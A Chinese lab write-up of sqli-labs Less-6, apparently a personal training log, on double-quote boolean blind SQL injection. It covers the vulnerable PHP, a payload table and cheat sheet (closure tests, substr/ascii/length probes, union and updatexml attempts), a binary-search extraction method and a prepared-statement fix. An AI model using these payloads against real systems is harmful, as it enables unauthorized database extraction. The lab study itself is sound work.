# sqli-labs Less-6 Writeup

- 日期：2026-12-21
- 环境：Kali Linux 2026.3 · Apache · PHP 8.4 · MariaDB 11.8 · sqli-labs
- 类型：双引号字符型布尔盲注（页面无列回显）
- 状态：已完成

## 1. 一句话结论

Less-6 的盲注机制和 Less-5 完全相同（不回显列，只有 `You are in...........` 与空白/500 断页两种状态），区别只在第 28 行给输入两边拼的是**双引号**、第 29 行**没有括号**，实际模板是 `WHERE id="$id"`：闭合补 `"` 再加 `--+`。另外 `1'`、`1' --+` 也会显示 `You are in`，是双引号字符串转数字的**假阳性**。

## 2. 源码定位

页面接收：`GET /sqli-labs/Less-6/?id=____`

关键代码：

```php
16  error_reporting(0);
20  $id=$_GET['id'];
28  $id = '"'.$id.'"';
29  $sql="SELECT * FROM users WHERE id=$id LIMIT 0,1";
30  $result=mysqli_query($GLOBALS["___mysqli_ston"], $sql);
31  $row = mysqli_fetch_array($result);
33  if($row) {
36      echo 'You are in...........';
40  } else {
44      print_r(mysqli_error($GLOBALS["___mysqli_ston"]));
```

我的理解：

- 第 28 行在输入两边各拼一个双引号，第 29 行直接放进 `id=$id`（没有额外引号、没有括号）→ 模板 `id="$id"`，闭合要补 `"`。
- 回显逻辑和 Less-5 一样：第 33 行只判断有没有行，第 36 行只 echo `You are in...........`，不打印 `username` / `password`，所以仍是布尔盲注。
- 报错分支：`print_r(mysqli_error(...))` 显示不到内容，原因与 Less-5 相同——`error_reporting(0)` 关闭显示 + PHP 8.4 的 mysqli 出错抛 `mysqli_sql_exception`，脚本 500 中止走不到第 44 行。

## 3. 复现步骤

> 「参数」列只写 `id=` 后面的内容。判据沿用 Less-5：有 `You are in...........` = 真；200 完整空白 = 假；500 断页（只剩 Welcome、缺底部图片）= 语法错误。

| # | 目的 | 参数 | 页面回显 | 说明了什么 |
|---|---|---|---|---|
| 1 | 正常访问 | `1` | You are in........... | 页面正常；有结果也只显示固定句子 |
| 2 | 单引号 | `1'` | You are in........... | 假阳性：`"1'"` 是双引号字符串，MySQL 转数字取开头的 1，等于查 id=1 |
| 3 | 单引号加注释 | `1' --+` | You are in........... | 仍是假阳性：`--+` 在双引号字符串内部只是普通字符；不能据此认定闭合成功 |
| 4 | 双引号 | `1"` | 500 断页 | 双引号提前闭合字符串，尾巴 `" LIMIT 0,1` 多出未配对的 `"`，语法错误 |
| 5 | 双引号闭合注释 | `1" --+` | You are in........... | `"` 闭合字符串、`--+` 注释掉尾巴 `" LIMIT 0,1`，语法恢复 → 本关闭合是 `"` |
| 6 | 恒真条件 | `1" and 1=1 --+` | You are in........... | 条件为真，仍返回 id=1 那一行 |
| 7 | 恒假条件 | `1" and 1=2 --+` | 200 空白 | 条件为假，返回 0 行；真/假两种页面可区分，盲注成立 |
| 8 | 猜库名首字母（对） | `1" and substr(database(),1,1)='s' --+` | You are in........... | 库名第 1 个字符是 `s` → 泄露一位 |
| 9 | 猜库名首字母（错） | `1" and substr(database(),1,1)='x' --+` | 200 空白 | 比较不成立 → 0 行 |
| 10 | 猜库名长度 | `1" and length(database())=8 --+` | You are in........... | 库名长 8 个字符 |
| 11 | union 验证 | `-1" union select 1,2,3 --+` | You are in........... | union 确实执行、有行，但页面不打印 2、3 → 联合查询拿不到数据，只能盲注 |
| 12 | 尝试报错注入 | `1" and updatexml(1,concat(0x7e,database()),1) --+` | 500 断页 | 与 Less-5 相同，mysqli 抛异常且不显示报错，报错注入不可用 |
| 13 | 脚本跑库名 | 见附录脚本 | `security` | 布尔盲注脚本（闭合改为 `"`）逐位问出 |
| 14 | 脚本跑表名 | 见附录脚本 | `emails,uagents,referers,users` | 与 Less-5 结果一致 |
| 15 | 脚本跑列名 | 见附录脚本 | `id,username,password` | 与 Less-5 结果一致 |
| 16 | 脚本拖账号密码 | 见附录脚本 | 13 组 `用户名:密码` | 与 Less-1 联合查询结果一致 |

## 4. 原理解释

1. 这关的 SQL 模板和 Less-5 差在哪？为什么闭合补 `"` 而不是 `'`？
   答：第 28 行给输入两边拼双引号、第 29 行是 `id=$id`（没有括号），模板是 `id="$id"`。字符串由双引号包着，所以只能用 `"` 闭合；闭合后尾巴还挂着 `" LIMIT 0,1`，用 `--+` 注释掉。Less-5 是单引号 `id='$id'`，所以补 `'`。
2. 为什么 `1'`、`1' --+` 也显示 `You are in`？可靠吗？怎么确认真的闭合成功？
   答：不可靠，是假阳性。`"1'"`、`"1' --+"` 整个是双引号字符串，单引号在里面只是普通字符，MySQL 将字符串转数字时只取开头的 `1`，仍然查到 id=1。确认闭合成功要看**结构性变化**：`1"` 变 500 断页、`1" --+` 恢复；或者 `-1" union select 1,2,3 --+` 出现 You are in；或者 `1" and 1=2 --+` 变空白。
3. 盲注脚本到底是怎么工作的？（重点）
   答：脚本只有三个零件：
   - `cond(expr)`：把条件拼成 `1" and (expr) --+` 发一次请求，页面有 `You are in` 返回 True，空白返回 False——本质就是替人反复改 URL、看页面。
   - `char_at(expr, pos)`：在 ASCII 32~126 里二分猜第 `pos` 位的字符。每次问 `ascii(substr((expr),pos,1))>mid`：真则字符在右半边，假在左半边，范围折半。
   - `dump(expr)`：先 `length_of(expr)` 二分问出总长度 n，再对第 1..n 位各调一次 `char_at` 拼成整串。
   
   追踪一次猜 `database()` 第 1 个字符（真实结果 `s`，ASCII 115）：

   | 步 | 问的问题 | 页面 | 范围缩到 |
   |---|---|---|---|
   | 1 | `ascii(...) > 79` | 真 | [80, 126] |
   | 2 | `ascii(...) > 103` | 真 | [104, 126] |
   | 3 | `ascii(...) > 115` | 假 | [104, 115] |
   | 4 | `ascii(...) > 109` | 真 | [110, 115] |
   | 5 | `ascii(...) > 112` | 真 | [113, 115] |
   | 6 | `ascii(...) > 114` | 真 | [115, 115] → `chr(115)='s'` |

   可打印 ASCII 共 95 个（32~126），2^7=128>95，所以每位最多 7 次请求就能锁定；先问长度是为了知道要循环多少位。
4. 为什么脚本里的表达式能直接写 `select group_concat(table_name) from ...`？
   答：`substr((expr),pos,1)` 的括号里可以是任意返回单值的子查询，`(select group_concat(...) ...)` 先算出整串（比如 `emails,...,users`），`substr` 再按位取出第 pos 个字符，`ascii` 转成数字给二分比较。
5. 页面三种状态怎么区分？和 Less-5 一样吗？
   答：一样。`You are in` = 真；200 完整空白（底部图片在）= 假；500 断页（只有 Welcome，缺底部图片）= 语法错误。
6. 报错注入为什么仍然打不通？根因和修复跟 Less-1 一样吗？
   答：`updatexml` 触发 XPath 报错，但 PHP 8.4 的 mysqli 抛 `mysqli_sql_exception` 直接 500 中止，第 44 行 `print_r` 走不到，`error_reporting(0)` 也没输出报错。根因同 Less-1（第 29 行把 `$id` 拼进 SQL，第 28 行只是包双引号、不是防护），修复同样是用 PDO/mysqli 的 `WHERE id = ?` 预处理，第 28 行拼接也要删掉。

## 5. 漏洞根因与修复

- 根因（一句话）：第 28 行用双引号包了一层输入，第 29 行 `$sql="SELECT * FROM users WHERE id=$id LIMIT 0,1";` 直接拼进 SQL 执行——输入里带 `"` 就能闭合逃出字符串，接上 `and substr(...)` 等条件，页面虽不回显列，但可通过 `You are in` 的有无逐位问出数据。
- 修复：与 Less-1、Less-5 相同，`WHERE id = ?` 预处理，并删掉第 28 行的引号拼接。

```php
$id = $_GET['id'];

$pdo = new PDO('mysql:host=localhost;dbname=security;charset=utf8mb4', 'sqli', 'sqli');

$stmt = $pdo->prepare('SELECT * FROM users WHERE id = ? LIMIT 1');
$stmt->execute([$id]);
$row = $stmt->fetch(PDO::FETCH_ASSOC);

if ($row) {
    echo 'You are in...........';
} else {
    echo '用户不存在';
}
```

- 预处理能否防住盲注：可以。`?` 只接收一个值，输入里的 `"`、`and`、`substr()` 都只被当作 id 的值参与比较，页面状态不再受控制。

## 6. 收获与遗留问题

- 收获：第二型盲注闭合（双引号 `"`）；再次验证“正常回显 ≠ 闭合成功”（`1'` 假阳性）；把盲注脚本拆成 `cond` + 二分 + 先长度后逐位三个零件，能照着追踪表讲清猜 `s` 的 6 步。
- 回看：能脱稿口述二分流程；下一关 Less-7 走 `outfile` 写文件（页面出现报错提示），到时候再看差异。

## 附：payload 速查

> 仅用于本地靶场 `http://localhost/sqli-labs/Less-6/`，只贴 `id=` 后面的内容。

| 用途 | payload |
|---|---|
| 正常 / 假阳性 | `1` / `1'`、`1' --+`（都会 You are in，但不是闭合成功） |
| 判断闭合 | `1"`（500 断页）/ `1" --+`（You are in） |
| 恒真 / 恒假 | `1" and 1=1 --+` / `1" and 1=2 --+` |
| 猜库名第 1 个字符 | `1" and substr(database(),1,1)='s' --+` |
| 猜库名长度 | `1" and length(database())=8 --+` |
| 盲注模板 | `1" and ascii(substr((<表达式>),<第几位>,1))><ASCII 中间值> --+` |
| 验证 union 被堵死 | `-1" union select 1,2,3 --+`（有 You are in，看不到 2/3） |
| 页面判据 | `You are in` = 真；200 完整空白 = 假；500 断页 = 语法错 |
| 脚本取数 | `python3 Less-6-blind.py` |

要点备忘：
- 闭合方式：`"` + `--+`（模板 `id="$id"`，第 28 行拼双引号、第 29 行无括号）
- ⚠️ 这关的坑：`1'`、`1' --+` 都会 You are in（`"1'..."` 转数字 1 的假阳性）；确认闭合要靠 `"` 相关的结构性变化
- 本关与 Less-5 唯一区别是闭合引号，盲注脚本只需把 `cond()` 里的 `1'` 换成 `1"`
- 报错注入不可用：`updatexml` 触发 500 断页
